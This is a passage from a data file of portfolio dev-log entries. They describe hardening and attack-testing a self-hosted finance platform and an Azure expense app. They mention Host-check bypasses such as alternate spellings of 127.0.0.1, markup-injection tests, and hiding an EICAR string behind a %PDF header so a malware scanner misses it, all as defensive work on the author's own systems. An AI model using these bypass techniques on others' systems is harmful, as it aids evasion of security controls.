      'The briefing and the dashboard now show settled plus pending as an estimate and write the split out. The 80% and 100% alerts and the payday plan read settled spending only, because an alert that has gone out cannot be recalled when a pending charge vanishes. A pending list older than 26 hours is left out, so a failing fetch cannot show old numbers as current. After the first deploy the pending total looked far too large next to the settled figure. Claude checked it against the settled data for duplicates before building on it. There were none, and the big charge was real.',
      "Claude broke each control to check its test. Dropping the masking, the transaction, the column grant, the size cap, the stale limit, the timezone handling and the transfer exclusion each failed a test, and so did making the alert read the combined figure. Two of the tests would have missed real failures. The first attack test ran as the table owner, but the page runs as the read-only role, where a query that reads the description fails with permission denied. Claude added a test that runs the meter's query as that role. The first leak check looked for the hostile strings themselves, which also appear on the page as payee names from the settled data, so it proved nothing until Claude put a canary prefix on every pending description.",
      'Data that changes after it is read should not be matched or merged. Rebuild the copy each time, keep it apart from the settled data, label anything built from it as an estimate, and keep it out of anything that cannot be undone.',
    ],
    tools: ['TypeScript', 'Postgres', 'Vitest', 'Akahu', 'Telegram'],
    tags: ['untrusted input', 'least privilege', 'data integrity', 'testing'],
  },
  {
    id: 'secure-expense-claims-entry-33-scanning-reported-on-but-off',
    date: '2026-10-16',
    category: 'Secure Expense Claims',
    title: 'Defender enrolment in Terraform, and a scanner that stayed off',
    workedOn: [
      'Put the Defender for Storage enrolment into Terraform with azurerm_security_center_storage_defender',
      'Found the pipeline applies it but malware scanning stays off, read back from the API',
      "Stopped a plan that would have deleted the scanner's firewall exception",
      'Next: document the manual step, turn Defender for Storage off and tear down',
    ],
    body: [
      'I moved the Defender for Storage enrolment into Terraform so a rebuilt storage account would not need the manual API call. The first apply failed with "already exists", because I had enabled that account by hand. After a rebuild it applied in five seconds, so I read the live setting back. Enrolment was on, but malware scanning was not: onUpload was off with the cap at -1, while the config said on with 10 GB.',
      "A plan showed Terraform wanting to change those two values, and applying it reported success, but the setting was still off afterwards. The same call run as my own user turned it on. I think the pipeline identity's Contributor role is the reason, but I have not proven it. I kept the resource for enrolment and drift detection, and I will document the manual call after each rebuild, because I would rather not widen the pipeline's roles to fix it.",
      'Turning scanning on exposed a second problem. Defender adds a firewall exception for its scanner to the storage account, and the next plan wanted to delete it. Applying that would have blocked the scanner, so no tags, and the API would have refused every download. I told Terraform to ignore that one attribute with ignore_changes, and the following plan showed no changes. A clean upload then got its tag within seconds and downloaded with a 200.',
      'The gate stayed fail-closed throughout, so no bad file got through, but I was left with a control that looked enabled and was off.',
      'A successful apply only tells me the API accepted the request, so I now read the live setting back before I trust a control.',
    ],
    tools: ['Terraform', 'Azure', 'Defender for Storage', 'GitHub Actions'],
    tags: ['fail-closed', 'malware-scanning', 'least-privilege', 'drift'],
    screenshots: [
      'SecureExpenseClaims/SEC83.webp',
      'SecureExpenseClaims/SEC84.webp',
      'SecureExpenseClaims/SEC85.webp',
      'SecureExpenseClaims/SEC86.webp',
    ],
  },
  {
    id: 'personal-ops-platform-entry-10-payday-plan-and-goals',
    date: '2026-10-15',
    category: 'Personal Ops Platform',
    title: 'Payday plan replaces budgets, and two tests that proved nothing',
    workedOn: [
      'Payday plan: rent and bills fixed, savings from what I spent under my target, goals by weight',
      'A message the morning after payday, sent once even across a restart',
      '/payday set takes several pairs and checks all of them before saving any',
      'Spending meter with one alert at 80% and one at 100% per fortnight',
      'Removed the budgets in three PRs and dropped the table last',
      'Attack batch E: ten tests, no findings',
      'Next: dependency scanning in CI',
    ],
    body: [
      'Claude replaced the monthly budgets with a payday plan. The morning after each fortnightly pay, the finance service sends one Telegram message that splits the pay. Rent and bills stay fixed, whatever I spent under my spending target goes to savings and investments, and the savings share is split across my goals by weight. It only suggests, because Akahu is read-only for me. The pay lands in the evening and Akahu stamps it 23:59:59, so it is not in my data until the 00:05 sync. A message on payday would plan from money it cannot see, so it goes out the day after.',
      'Three controls carry it. The last payday the message covered is stored in the database and written only after the send succeeds, so a restart repeats nothing and a failed send retries for three more days. One /payday set message can carry every setting, and every pair is checked before any is saved. A spending meter sends one alert at 80% and one at 100% per fortnight, and the stored alert state names the payday it belongs to, so the next fortnight starts clean without a reset job.',
      'Claude broke each control to see its test fail. Saving pairs as they were read, instead of checking them all first, failed 22 tests. Removing the call that marks the message as sent failed three. Two of the checks proved nothing at first: one ran without the database settings, so every database test was skipped, and one still passed when >= was changed to > because no test used exactly 100%. I gave the payday anchor as the day after pay, and the code expects the payday itself. CI lint also failed on a regular expression the deleted budget code had left behind, which typecheck and 584 tests had not caught.',
      "Most of the threat model section for this phase already had tests from the earlier steps, so the attack batch added ten. Eight cover bad pairs in one message, one sends a stranger's commands through the real handler, and one sends the message twice across a restart against the real table. None found a bug. Claude dropped the budgets table last, in its own migration, because it deletes the limits and cannot be undone.",
      'Build the replacement, move each caller over in its own PR, delete the old code and drop the data last, and every PR in between can ship. A test counts once it has been seen to fail on broken code.',
    ],
    tools: ['TypeScript', 'Postgres', 'Vitest', 'Telegram', 'Akahu'],
    tags: ['idempotency', 'input validation', 'threat modelling', 'alerting'],
  },
  {
    id: 'secure-expense-claims-entry-32-fail-closed-receipt-downloads',
    date: '2026-10-15',
    category: 'Secure Expense Claims',
    title:
      'Fail-closed receipt downloads, and a scanner that was never switched on',
    workedOn: [
      'API refuses to serve a receipt unless Defender for Storage tagged it "No threats found"',
      'Made a custom Storage Blob Tag Reader role with tags/read only',
      'Found the rebuilt storage account was never enrolled in Defender for Storage and fixed it through the API',
      'Next: move the Defender enrolment into Terraform',
    ],
    body: [
      'The API now refuses to serve a receipt unless the blob\'s Defender for Storage index tag, "Malware Scanning scan result", says "No threats found". Anything else is a 409: a malicious tag, a missing tag, or a scan that never ran. I chose fail-closed on purpose, so that a broken or missing scanner blocks downloads instead of letting everything through.',
      "The first Azure test returned a 500 instead of the 409 I expected. The API's Storage Blob Data Contributor role can read and write blobs but cannot read index tags, so the tag lookup came back 403. I made a custom role, Storage Blob Tag Reader, with exactly one data action (tags/read) and no tag write, because an API that can write tags could mark a malicious receipt clean. The pipeline can't create roles, so I made the role by hand and widened the deploy identity's RBAC-admin condition so Terraform can assign it.",
      'The second problem came after a rebuild. The subscription-level Defender for Storage plan was on, but the new storage account was not enrolled: per-account setting off, no Event Grid topic, so no tags, and the gate refused everything. The portal\'s Enable button sat on "Enablement in progress" with no write in the Activity Log, so I set it with a direct call to the defenderForStorageSettings API. Tags landed within seconds after that. I proved the gate three ways: a clean blob downloads (200), a blob I retagged "Malicious" is refused (409), and a blob with its tags deleted is refused (409). The storage firewall also blocked my own IP from the tag view until I added it.',
      'I accepted that anyone with tag write access can still change a tag, so the gate is only as strong as who holds that permission. Enrolment is still a manual step, so moving it into Terraform is next.',
      'A fail-closed gate only helps if the scanner behind it is running. Mine did what I built it to do while the scanner was off, and the only symptom was a refused download.',
    ],
    tools: [
      'Azure',
      'Defender for Storage',
      'Blob index tags',
      'Azure RBAC',
      '.NET',
    ],
    tags: ['fail-closed', 'malware-scanning', 'least-privilege', 'custom-role'],
    screenshots: [
      'SecureExpenseClaims/SEC78.webp',
      'SecureExpenseClaims/SEC79.webp',
      'SecureExpenseClaims/SEC80.webp',
      'SecureExpenseClaims/SEC81.webp',
      'SecureExpenseClaims/SEC82.webp',
    ],
  },
  {
    id: 'personal-ops-platform-entry-9-read-only-dashboard',
    date: '2026-10-14',
    category: 'Personal Ops Platform',
    title: 'A read-only dashboard, and two limits the attack tests found',
    workedOn: [
      "Wrote the dashboard's threat model section (D1 to D9) and ADR 11 before any code",
      'Dashboard on node:http: Host allowlist, GET only, one password, two fixed paths, a policy with no inline script or style',
      'Read-only Postgres role (SELECT on four tables) taken on at connection start',
      '31 attack tests: markup breakouts, card numbers, 300 wrong passwords, Host spellings, a dead database',
      'Live retest on the mini PC, with an INSERT and a DELETE as dashboard_ro refused',
      'Next: the payday plan, then dependency scanning in CI',
    ],
    body: [
      'Claude added a read-only dashboard to the platform: a web page on the mini PC that shows spending against my budgets, subscriptions and job health. A new web page on a box that holds my bank data is a new way in, so the threat model section and an ADR came before any code. The page is plain node:http. Each request is checked in order: the Host name against an allowlist, the method (GET and HEAD only), one password with a constant-time compare, then a fixed list of two paths. It connects to Postgres as dashboard_ro, a role with SELECT on four tables, and the port is published on 127.0.0.1 only, so I reach it through an SSH tunnel. The dashboard in my screenshot is running on made-up data.',
      'The first Host check parsed the header with the URL parser. When Claude wrote the attack test, 127.1 and 2130706433 both passed, because the parser rewrites them to 127.0.0.1. Claude replaced it with a strict pattern that compares the name as written. The read-only role showed a second limit. Claude expected RESET ROLE to undo it, and it does not, because the role comes from the connection options and that is the session default. But SET ROLE to the login user works, so a session that can run arbitrary SQL can leave the role. The dashboard runs fixed queries only, so I accepted that, and Claude pinned it with a test and wrote it into the ADR along with the fix, a login role with its own password.',
      'For markup injection Claude planted script tags and attribute breakouts as a merchant name, a category and a budget name, then fetched the real page over a socket. Searching the response for a script tag misses a quote that ends an attribute early, so the test checks that every < on the page opens a tag the page writes, with only attributes it uses. The first two versions of that check flagged valid markup and then words inside quoted values, and Claude fixed the checker. Claude also broke the escaping, then only the quote escaping, then the digit masking, and each one failed its test. The 31 attack tests found no bypass.',
      'Then Claude repeated the checks that need no write access on the live box. Port 3100 does not answer over the LAN. A missing or wrong password gets a 401, a wrong Host a 403, a POST a 405 and a traversal path a 404. The container has a read-only filesystem and no capabilities. As dashboard_ro, an INSERT, a DELETE and a read of the rules table were each refused, inside a transaction that was rolled back.',
      'The attack tests found two limits that reading the code would not have shown: a second spelling of the same address passing the Host check, and a read-only role that one statement could undo. Each is now a test, and the role is a recorded decision in an ADR.',
    ],
    screenshots: ['PersonalOps/PO24.webp', 'PersonalOps/PO25.webp'],
    tools: ['Node.js', 'PostgreSQL', 'Vitest', 'Docker Compose'],
    tags: ['least privilege', 'DNS rebinding', 'XSS', 'CSP'],
  },
  {
    id: 'secure-expense-claims-entry-31-defender-malware-scanning',
    date: '2026-10-13',
    category: 'Secure Expense Claims',
    title: 'Defender malware scanning, and a test file that got past it',
    workedOn: [
      'Triaged the Defender for Cloud recommendations as fix, accept or false positive',
      'Turned on Defender for Storage malware scanning',
      'Uploaded a malicious test receipt through the app and a plain one straight to the container to see what the scanner caught',
    ],
    body: [
      'Defender for Cloud had already assigned its own default initiative to the subscription, so I got eleven recommendations I never asked for. I wrote each one up as fix, accept or false positive. Two storage ones turned out to be stale: Defender had evaluated the freshly rebuilt account and later re-evaluated it as healthy, which matched my own policies. The three email-notification ones were a real fix, one free security contact setting. Along the way I turned on the paid CSPM plan by accident, saw the 30-day trial counter in the CLI, and switched it off.',
      'Then I turned on Defender for Storage with malware scanning and uploaded a receipt through the app made of an EICAR test string behind a %PDF header, because the app only checks the first bytes. The app accepted it four times, and the scanner tagged every blob "No threats found" within a second. EICAR is only recognised at the start of a file, so the header the app demands hides it. For a while I thought scanning wasn\'t running, because the portal showed no tags. It was a permissions problem: Owner is a control plane role, and listing or searching blob index tags needs a data role.',
      "With Storage Blob Data Owner I could see the tags. I then uploaded a plain EICAR file straight to the container, bypassing the app. It was tagged Malicious, a high severity alert fired, and the email I set up in the triage step arrived. So the control works, and the gap is between what the app lets in and what the scanner can recognise. I also noted that those tags can be edited by anyone with tag write permission, so they're a signal and not a lock.",
      'The %PDF header check in my app hid the EICAR string from the scanner, so I now treat whatever sits in front of a scanner as part of the control.',
    ],
    tools: [
      'Microsoft Defender for Cloud',
      'Defender for Storage',
      'Azure Portal',
      'Azure CLI',
    ],
    tags: ['defender', 'malware-scanning', 'file-upload', 'triage'],
    screenshots: [
      'SecureExpenseClaims/SEC75.webp',
      'SecureExpenseClaims/SEC76.webp',
      'SecureExpenseClaims/SEC77.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-30-azure-policy-guardrails',
    date: '2026-10-13',
    category: 'Secure Expense Claims',
    title: 'Azure Policy guardrails, and a pipeline that cannot remove them',
    milestone: true,
    workedOn: [
      'Assigned eight built-in Azure Policy definitions to the resource group, ran them in Audit for a clean baseline, then switched seven to Deny',
      'Tried to break each one as Owner in the portal',
      'Proved the pipeline identity cannot write policy assignments',
    ],
    body: [
      "I assigned eight built-in policies to the expense claims resource group: no shared key on storage, no public blobs, restricted storage network access, HTTPS only on storage and the Container App, no public network on Postgres, Entra-only auth on Postgres, and an allowed-locations list. I did it by hand rather than through Terraform, on purpose. The pipeline is Contributor, and Contributor can't write policy assignments, so the thing that builds the environment can't switch off its own guardrails. They also sit on the resource group, so they survive the nightly teardown.",
      'I ran them in Audit first and triggered a scan. All eight came back Compliant, with each check covering the one resource it should. Then I switched seven to Deny (the Entra-only one has no Deny effect) and tried to break each one in the portal as Owner: turning shared keys back on, enabling anonymous blob access, turning off secure transfer, opening the storage network, enabling Postgres public access, allowing insecure ingress, and creating a storage account in West US. Every one failed with RequestDisallowedByPolicy and our message pointing at the policy doc. I checked afterwards that nothing had changed.',
      "The pipeline test went differently from what I expected. I opened a PR adding a policy assignment in Terraform. The plan went green with one to add, because a plan only reads state and never tries the write. After merge and approval the apply failed with a 403, since Contributor can't write Microsoft.Authorization. I reverted it straight away so main didn't drift from Azure. I also found that the allowed-locations assignment stores no effect at all and falls back to the policy's default of Deny, so the portal showing Deny was right.",
      'The green plan only showed what Terraform intended, so I now find out what an identity can do by making it try.',
    ],
    tools: ['Azure Policy', 'Azure Portal', 'Terraform', 'GitHub Actions'],
    tags: ['azure-policy', 'guardrails', 'least-privilege', 'devsecops'],
    screenshots: [
      'SecureExpenseClaims/SEC66.webp',
      'SecureExpenseClaims/SEC67.webp',
      'SecureExpenseClaims/SEC68.webp',
      'SecureExpenseClaims/SEC69.webp',
      'SecureExpenseClaims/SEC70.webp',
      'SecureExpenseClaims/SEC71.webp',
      'SecureExpenseClaims/SEC72.webp',
      'SecureExpenseClaims/SEC73.webp',
      'SecureExpenseClaims/SEC74.webp',
    ],
  },
  {
    id: 'personal-ops-platform-entry-8-attacking-my-own-server',
    date: '2026-10-12',
    category: 'Personal Ops Platform',
    title:
      'Attacking my own server: a mask that could be searched around, and tests that tested nothing',
    workedOn: [
      'Wrote a threat model with 22 threats before attacking anything, and approved it first',
      'Built a raw socket harness and about 200 attack tests against a local copy of the server and its tools',
      'Fixed 17 findings, none of them a way in from outside, and broke each fix on purpose to check its test',
      'Decided an audit line, one token and no rate limit in an ADR',
      'Deployed to the mini PC and repeated the read-only checks from my laptop',
    ],
    body: [
      'Claude wrote the threat model from the code before attacking anything: a trust-boundary diagram, four kinds of attacker, and 22 threats in STRIDE tables for the MCP server, the text that reaches Claude through the tools, and the bot, the diary file and the notes folder. Anything not yet checked was marked to test, so a bypass only counted once a test showed it. I approved the model before any attack ran. The attacks ran against a local copy with a throwaway database, and the live mini PC only got read-only checks. A failing test was a finding, and no test was weakened to make it pass.',
      "Seventeen things came out of it, all fixed, none a way in from outside. The worst was the masking. The tools hid long numbers from the output, but the search filter and the rule matching ran on the unmasked text, so someone could ask whether a card number started with a given prefix and narrow it one step at a time. Claude only saw it by reading the query before writing the attack. The others: a two-letter category rule moved most of a test database to Income in one call, a newline in a payee printed a fake transaction row, the server parsed a stranger's body before it checked the token, and failed token guesses left no trace in the log. Batch C was smaller things, such as notes ingest following a symlink out of the folder, no limit on file size or memory, and a network error that could carry the bot token.",
      'A lot of what went wrong was in the tests themselves. Seven of the first twelve failing tests were wrong assumptions, and two were the client waiting on a reply. A test for a pagination loop ran its own process out of memory, which was the finding but a poor way to fail. When Claude broke each fix on purpose, four survived. Three had two layers guarding the same thing, so removing one changed nothing, and one test sent a body over the 100 KB limit, so it was refused before it reached the code it claimed to test. Claude added a test per layer and rewrote that one to read the log line.',
      "I decided three open questions in an ADR. Every authenticated request now writes one audit line with the tool and the argument names and never the values. One token with every tool is accepted, because the write tools only change categories and a rule that matches more than a quarter of the transactions is refused. There is no rate limit, because the token is long and random and a limit would let a stranger lock me out. Then Claude deployed seven merges to the mini PC and repeated the checks from my laptop. Bad JSON with no token is now a 401 and not an HTML page naming Express, and a wrong token shows up in the box's log. One row in the retest table proves little, because my live data has no row for the search to find, and the table says so.",
      'A mask has to cover what a caller can ask for as well as what the tool shows, and a test counts once the thing it guards has been broken and the test has been seen to fail.',
    ],
    screenshots: ['PersonalOps/PO21.webp', 'PersonalOps/PO22.webp'],
    tools: [
      'TypeScript',
      'vitest',
      'Express',
      'PostgreSQL',
      'curl',
      'Docker Compose',
    ],
    links: [
      {
        label: 'Security Testing',
        url: 'https://github.com/charles-goodsir/personal-ops-platform/blob/main/docs/security-testing.md',
      },
      {
        label: 'Risk Assessment',
        url: 'https://github.com/charles-goodsir/personal-ops-platform/blob/main/RISK_ASSESSMENT.md',
      },
    ],
  },
  {
    id: 'personal-ops-platform-entry-7-outside-check-repo-rules',
    date: '2026-10-12',
    category: 'Personal Ops Platform',
    title:
      'A check on the watchdog: an outside ping, a schedule left on defaults, and a push GitHub refused',
    workedOn: [
      'Made the bot ping a Healthchecks.io check after each watchdog check that worked, so an email arrives if the bot or Telegram goes down',
      'Stopped the bot on the mini PC to make the alert fire',
      'Found the check was still on its default 1 day schedule and changed it to 5 minutes with a 10 minute grace',
      'Made the repo public with a ruleset on main, secret scanning and push protection',
      'Tried a direct push to main and watched GitHub reject it',
    ],
    body: [
      "The watchdog from the last phase had a hole already written down: it runs in the bot service and sends through Telegram, so if either is down, nothing alerts me. Claude added a check from outside the mini PC. After each watchdog check that worked, the bot sends one empty request to a Healthchecks.io check, and Healthchecks emails me when the requests stop. If the watchdog's own check fails, because the database is unreachable, it does not ping, since a watchdog that cannot read the heartbeats is not working. A failed ping is only logged, so a dead Healthchecks cannot stop the real alerts. The ping URL holds a random id that is the only secret, so it lives in .env at mode 600, must be https, and never appears in a log or an error. I chose email as the channel because Telegram might be the thing that is down. I did not use Uptime Kuma, which would need a second machine, or my own Cloudflare Worker, where I would be writing the alert logic myself.",
      "To test it Claude stopped the bot on the mini PC and waited. The first screenshot of the check showed it was still on Healthchecks' defaults: a period of 1 day and a grace time of 1 hour. With those, stopping the bot would have taken about a day to alert. I changed it to a 5 minute period and 10 minutes of grace. Then I clicked Ping now on the page, which counts as a real ping and reset the clock, so nothing arrived when I expected it. I left it alone, the check went down, and the email came through. Then the bot was started again.",
      'The same day I made the repo public. Claude scanned all 60 commits with gitleaks first and found no secrets. Then Claude added a ruleset on main: changes need a pull request, the CI check has to pass, and force pushes and deletion are blocked. I let admins bypass for pull requests only, so I can merge past a failing check in an emergency but cannot push straight to main. Secret scanning with push protection and Dependabot alerts went on too. To test the ruleset Claude made an empty commit and pushed it at main. GitHub rejected it with a message that changes must be made through a pull request and that the required check was expected.',
      "The ping proves that the bot service, its database connection and the watchdog loop are alive. It does not prove Telegram works, and it does not say which job is stale, which is still the watchdog's work. If Healthchecks and the mini PC fail together, nothing alerts me, and I accepted that. Claude did not test the force push and deletion rules separately: the delete attempt was refused only because main is the default branch, and a force push would have hit the pull request rule first.",
      "A monitor is only as good as its settings, and the defaults were set for someone else's job, so read them and then make the thing fail once to see when you hear about it.",
    ],
    screenshots: ['PersonalOps/PO19.webp', 'PersonalOps/PO20.webp'],
    tools: [
      'Healthchecks.io',
      'GitHub rulesets',
      'gitleaks',
      'TypeScript',
      'Docker Compose',
    ],
  },
  {
    id: 'personal-ops-platform-entry-6-job-heartbeats-watchdog',
    date: '2026-10-12',
    category: 'Personal Ops Platform',
    title:
      'Making silent failures loud: job heartbeats, a watchdog, and an alert I triggered on purpose',
    workedOn: [
      'Added a job_runs table and a heartbeat for the finance sync, notes scan, backup, briefing and summary',
      'Built a /status command and a watchdog in the bot service that share one set of staleness limits',
      'Backdated the notes scan heartbeat by 20 hours to make the alert fire on the real service',
      'Wrote ADR 8 and updated the README with the limits I accepted',
    ],
    body: [
      'Until this phase, every background job on the mini PC failed quietly. A failed sync or briefing retried and wrote a log line, so I would only find out when I noticed something missing. Claude added a job_runs table with one row per job: the last success and the last attempt. Each job records a heartbeat when it finishes, and the backup script does the same through psql. The table stores no error text, because errors can carry URLs, tokens or payee names, and the table ends up in a chat. A failure just leaves the old success time where it was.',
      'A job is stale when its last success is older than its limit: one hour for the notes scan, 13 hours for the finance sync, 26 hours for the backup and the briefing, and 8 days for the summary. Each limit is the schedule plus slack. The /status command and the watchdog both read the same rules, so they cannot disagree. The watchdog runs in the bot service every 5 minutes. It sends one alert per incident with the job name and its age, then one message when the job works again. It sends the alert before it marks it as sent, so a Telegram failure means the next check tries again. A job that has never run does not alert.',
      'To test it Claude did not change a limit or add a test hook. It backdated the notes scan heartbeat by 20 hours in the database and waited. About 90 seconds later Telegram showed "Notes scan has not succeeded for 20h." When the next real rescan ran, it sent "Notes scan is working again." The unit tests use a fake clock, so this was the first time the whole path ran for real: the table, the rule, the check, the message and the all-clear. One small thing came up on deploy. The backup container had to be restarted to load the new bind-mounted script, because it was still running the copy it had already read.',
      "The README lists what this does not cover. The watchdog lives in the bot service and sends through Telegram, so if either is down, nothing alerts me. The briefing counts as a success even when one section shows as unavailable, because the message still went out. The notes scan heartbeat shows the scheduler is alive, not that every file edit was indexed. The real fix for the first limit is a check from outside the box, so a dead-man's switch is on the ideas list.",
      'A monitor that runs on the thing it watches shares its failures, and a check only means something once you have made it fire on the real system.',
    ],
    screenshots: [
      'PersonalOps/PO18.webp',
      'PersonalOps/PO16.webp',
      'PersonalOps/PO17.webp',
    ],
    tools: [
      'TypeScript',
      'PostgreSQL',
      'Telegram Bot API',
      'Docker Compose',
      'vitest',
    ],
  },
  {
    id: 'personal-ops-platform-entry-4-host-hardening-scan',
    date: '2026-10-12',
    category: 'Personal Ops Platform',
    title:
      'Hardening the mini PC before it holds bank data, and a scan that said the host was down',
    workedOn: [
      'Scanned the mini PC from my laptop: only SSH and the MCP port answered',
      'Disabled cups, cups-browsed and ModemManager, and deleted the old Azure DevOps agent folder',
      "Confirmed Ubuntu's security origin in the unattended-upgrades log",
      'Wrote the disk encryption decision into the README',
      'Next: check the first scheduled briefing',
    ],
    body: [
      'Before I trusted the mini PC with bank data, Claude worked through the host list I had put off. It started read-only: listening ports, running services, update timers and the disk. A scan from my laptop found only SSH on 22 and the MCP server on 3000, which is what I wanted. But three services I never use were running: cups, cups-browsed and ModemManager. That is a printer service and a modem manager on a wifi-only box with no printer. They listened on localhost only, so the scan could not see them.',
      "Claude disabled all three and deleted the 892 MB folder left by the Azure DevOps build agent from my old pipeline project. The agent service was already disabled, but the folder was still there. Claude also read the unattended-upgrades log instead of trusting the config. It lists origin=Ubuntu,archive=noble-security among the allowed origins, which is the fix for Mint's default config missing Ubuntu's security updates. The scan gave the same two open ports before and after, so removing those services shrank what runs on the box and left what is reachable unchanged.",
      'The first run of nmap said the host seemed down, because nmap pings first and the firewall drops pings. Adding -Pn skipped the ping. The full scan was slow because each dropped packet waits for a timeout, and silence is what I want from a closed port when I scan from outside.',
      'I decided not to encrypt the disk. Encrypting an existing root disk means a reinstall, the realistic threat is someone taking a home PC, and the Akahu and API tokens can be revoked. The reasoning is in the README, and the change waits for the next rebuild. SSH password login stays behind the LAN-only rule and fail2ban, and I left Avahi running.',
      "I got one thing wrong. I said the morning briefing had arrived, but what I had seen was my own test message, and the mini PC's clock showed the scheduled run was still hours away. A manual run proves the sections and the config. Only an unattended morning proves the timer.",
      'Check each claim against the thing that can show it: a scan from another machine for what is reachable, a log for what ran, and a scheduled run for the schedule.',
    ],
    screenshots: ['PersonalOps/PO10.webp', 'PersonalOps/PO11.webp'],
    tools: [
      'Linux Mint',
      'ufw',
      'nmap',
      'systemd',
      'unattended-upgrades',
      'Docker Compose',
    ],
  },
  {
    id: 'personal-ops-platform-entry-3-finance-agent-masking',
    date: '2026-10-12',
    category: 'Personal Ops Platform',
    milestone: true,
    title:
      'Bank data on my own hardware, and the card digits my mask let through',
    workedOn: [
      'Synced Akahu transactions with no account numbers stored, and categorised them with my rules first and Claude Haiku second',
      'Masked descriptions before they leave the box, and sent only aggregates in a weekly Telegram summary',
      'Deployed Phase 3 to the mini PC with nightly backups',
      'Next: the daily briefing',
    ],
    body: [
      "Phase 3 gives Claude my bank transactions, so I treated every step as a question about what leaves the mini PC. Akahu supplies the data. The parser never reads account numbers or holder names, so the table has no column to store them. A keys-only look at real transactions showed another party's account number on 53% of rows, so the whole meta block is dropped. Claude Haiku categorises from masked descriptions and amounts, and my own rules always override it.",
      "The tests passed, and real data still showed gaps. The first live run categorised 750 transactions, then failed on a category that wasn't in my list. The SDK's zod helper had turned my enum into a description, so the API was only hinted at the list. Claude wrote the JSON schema by hand with a real enum, the remaining 1,400 went through, and a test now checks the tool schemas carry the enum too. Later a Ticketmaster description ended in six asterisks and four digits. The bank had masked the card number, but the six-digit mask let the last four through. Anything after a run of asterisks is now replaced.",
      'The weekly Telegram summary reaches the model as aggregates: totals, category sums and a few payee names with digits masked. A test serialises the digest and checks that the account name, a card number and the description text are absent. Claude removed the masking to confirm, and two tests failed. Payment references are text written by whoever pays me, so the only tools that change data can set categories and nothing else.',
      'The deploy showed the same pattern. Docker created the backups folder as root on the mini PC, the dump failed, and the container kept showing as running until Claude made a failed dump exit. Deploying the finished phase brought the mini PC forward six PRs, and the first sync pruned 1,310 old rows and categorised the 840 that remained.',
      'A control counts once it has been broken and a test has failed, and real data shows gaps that a hand-made fixture never will.',
    ],
    screenshots: [
      'PersonalOps/PO7.webp',
      'PersonalOps/PO8.webp',
      'PersonalOps/PO9.webp',
    ],
    tools: [
      'TypeScript',
      'MCP',
      'Akahu',
      'Claude API',
      'PostgreSQL',
      'Telegram',
      'Docker Compose',
    ],
  },
  {
    id: 'personal-ops-platform-entry-2-local-knowledge-base',
    date: '2026-10-10',
    category: 'Personal Ops Platform',
    title: 'A knowledge base that stays on my own hardware',
    milestone: true,
    workedOn: [
      'Added notes search to the MCP server, with embeddings from a local Ollama model on the mini PC',
      "Moved the CI database image from Docker Hub to GitHub's registry, pinned by digest",
      'Next: the finance agent',
    ],
    body: [
      'Claude added a knowledge base to my personal ops platform so it can answer questions from my own notes and cite the file each answer came from. The control I cared about was keeping the notes at home. Embedding a note sends all of it to the model, so the embedding model runs locally with Ollama on the mini PC instead of calling a hosted API. Ollama publishes no port, the notes folder is mounted read-only, and the notes directory is in .gitignore and .dockerignore so a note can\'t end up in git or in an image. The embedding model, nomic-embed-text, expects "search_document:" in front of stored text and "search_query:" in front of questions. Leaving them off gives worse results and no error.',
      "The first PR failed before any of the code ran. GitHub's runners couldn't pull the Postgres image from Docker Hub. Anonymous pulls hit the rate limit, then the login server timed out. A Docker Hub token didn't help, because the same login endpoint timed out from my laptop too. Claude copied the image to GitHub's own registry with docker buildx imagetools create, which keeps the digest identical, so the pin in CI still names the exact image that was tested. CI pulls it with the token every run already gets, so there's no long-lived secret to manage. I also merged one PR before its own check finished, which GitHub Free doesn't block on a private repo.",
      "Testing on the real target caught two problems. In the deployed stack, search failed because the MCP server's container had no address for Ollama and looked for it on itself, which no unit test could see. On my Mac, Docker Desktop never passed a file delete into the container, so the index kept a note I had removed. On the mini PC's native Linux mount the same delete showed up straight away, and a 15-minute rescan stays as a backstop. The first index of 102 notes took about 25 minutes on CPU, which is the cost of keeping embeddings local.",
      "Searching my real notes turned up one more bug: a chunk that started halfway through a word. A long bullet list was being cut every 1500 characters. The splitter now breaks at lines, then sentences, then words, and a chunker version in each file's hash makes the mini PC re-index when the chunking changes.",
      'A test proves the environment it ran in, so the rest gets proved on the machine the service runs on.',
    ],
    tools: [
      'TypeScript',
      'MCP',
      'Ollama',
      'pgvector',
      'Docker Compose',
      'GitHub Actions',
    ],
    tags: ['Personal Ops Platform', 'data privacy', 'supply chain', 'homelab'],
    screenshots: [
      'PersonalOps/PO4.webp',
      'PersonalOps/PO5.webp',
      'PersonalOps/PO6.webp',
    ],
  },
  {
    id: 'personal-ops-platform-entry-1-mcp-foundation-firewall',
    date: '2026-10-09',
    category: 'Personal Ops Platform',
    title: "An MCP server on my own hardware, and a firewall I'd forgotten",
    workedOn: [
      'Set up a TypeScript monorepo with Postgres, pgvector and an MCP server on the mini PC',
      'Added bearer token auth with rotation and a Host allowlist, gitleaks, CI and a Docker Compose deployment',
    ],
    body: [
      "Claude set up the foundation for a self-hosted platform on my home mini PC. It's a TypeScript monorepo with Postgres and pgvector, and an MCP server so Claude can call tools that run on my own hardware. Each step went through its own PR, and it ends with a gitleaks pre-commit hook, CI and a Docker Compose deployment. When an MCP server talks over stdio, stdout is the protocol channel, so one log line printed to stdout corrupts the connection. All logs go to stderr.",
      'For the HTTP transport Claude used bearer token auth with more than one valid token at a time, so a new one can be rotated in before the old one is removed. Tokens are hashed before a constant-time compare, and requests with a Host header that isn\'t on an allowlist are rejected. Claude tested it by sending no token, a wrong token, a Basic auth header and a spoofed Host header, and got 401, 401, 401 and 403. When I connected Claude Code, it failed with a 401. I had pasted my token without the word "Bearer" in front of it, so my own auth check rejected me, which at least showed it was working.',
      "On deploy, the server was listening on the mini PC and answered locally, but connections from my laptop timed out. I was first told that ufw doesn't apply to Docker ports, then told to add a ufw allow rule. Both were wrong for my box. Months earlier I had added a custom DOCKER-USER chain that drops all forwarded container traffic except port 8080. ufw status showed an 8080 rule that wasn't what let 8080 through. Claude added a RETURN line for port 3000 and reloaded, and it worked.",
      'I kept the repo private, which on GitHub Free means no branch protection. Every change still goes through a PR, but nothing enforces it until I make the repo public.',
      'Read the firewall rules that are actually loaded before trusting a summary of them, including your own summary from months ago.',
    ],
    tools: [
      'TypeScript',
      'MCP',
      'PostgreSQL',
      'pgvector',
      'Docker Compose',
      'ufw',
      'gitleaks',
    ],
    tags: ['Personal Ops Platform', 'authentication', 'firewall', 'homelab'],
    screenshots: [
      'PersonalOps/PO1.webp',
      'PersonalOps/PO2.webp',
      'PersonalOps/PO3.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-29-twenty-eight-attacks',
